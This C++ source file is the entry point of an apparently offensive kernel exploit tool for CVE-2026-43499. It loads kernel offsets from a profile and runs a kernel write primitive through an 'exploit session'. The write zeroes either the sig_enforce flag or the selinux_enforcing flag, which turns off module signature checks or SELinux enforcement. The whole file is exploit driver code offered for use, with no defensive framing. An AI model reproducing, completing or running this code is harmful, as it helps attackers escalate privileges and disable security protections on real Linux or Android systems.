#include "common.h"

#include "profile/entry.h"
#include "session/backend/cve_2026_43499_backend.hpp"
#include "support/fatal_error.hpp"

#include <array>
#include <cstdlib>
#include <string_view>

using namespace lsprivilege;

namespace {
    bool parse_hex_u64(const char *arg, uint64_t *out) {
        if (!arg || !arg[0] || arg[0] == '-') return false;
        errno = 0;
        char *end = nullptr;
        const unsigned long long parsed = strtoull(arg, &end, 16);
        if (errno != 0 || !end || *end != '\0') return false;
        *out = static_cast<uint64_t>(parsed);
        return true;
    }
}

int main(int argc, char **argv) {
    try {
        /* Usage:
         *   3 args: <text_hex> <zero|selinux> <profile_path>
         * The write target offset comes from the profile; the runtime address
         * is resolved by ghostlock as _text + profile offset. */
        if (argc != 4) {
            pr_error("usage: %s <text_hex> <zero|selinux> <profile_path>\n", argv[0]);
            return 1;
        }

        uint64_t text_base = 0;
        if (!parse_hex_u64(argv[1], &text_base) || text_base == 0) {
            pr_error("invalid kernel text base: %s\n", argv[1]);
            return 1;
        }

        const std::string_view mode(argv[2]);
        bool leaf = true;
        if (mode == "zero") {
            leaf = true;
        } else if (mode == "selinux") {
            leaf = false;
        } else {
            pr_error("unknown write mode: %s (expected zero or selinux)\n", argv[2]);
            return 1;
        }

        const char *profile_path = argv[3];
        profile::kernel_offsets decoded = {};
        std::array<char, 256> release_buf{};
        binary_profile::component_ids ids{};
        if (profile_entry::read_priv1_file(profile_path, &decoded, release_buf.data(),
                                           release_buf.size(), &ids) != 0) {
            pr_error("cannot load profile: %s\n", profile_path);
            return 1;
        }
        if (decoded.route_kind() != profile::RouteKind::MulticastWaiter) {
            pr_error("profile route is not multicast_waiter\n");
            return 1;
        }
        const uint64_t target_offset =
                leaf ? decoded.offsets.sig_enforce : decoded.offsets.selinux_enforcing;
        if (target_offset == 0) {
            pr_error("profile missing %s offset\n",
                     leaf ? "sig_enforce" : "selinux_enforcing");
            return 1;
        }

        auto &runtime = config::runtime_config_snapshot();
        runtime.write.enabled = true;
        runtime.write.target_offset = target_offset;
        runtime.write.kernel_text_base = text_base;
        runtime.write.leaf = leaf;

        auto &session = session::g_exploit_session;
        const session::StageResult result =
                session::backend::Cve2026_43499Policy::run_write(session, decoded);
        return result == session::StageResult::Failed ? 1 : 0;
    } catch (const FatalError &) {
        return 1;
    }
}
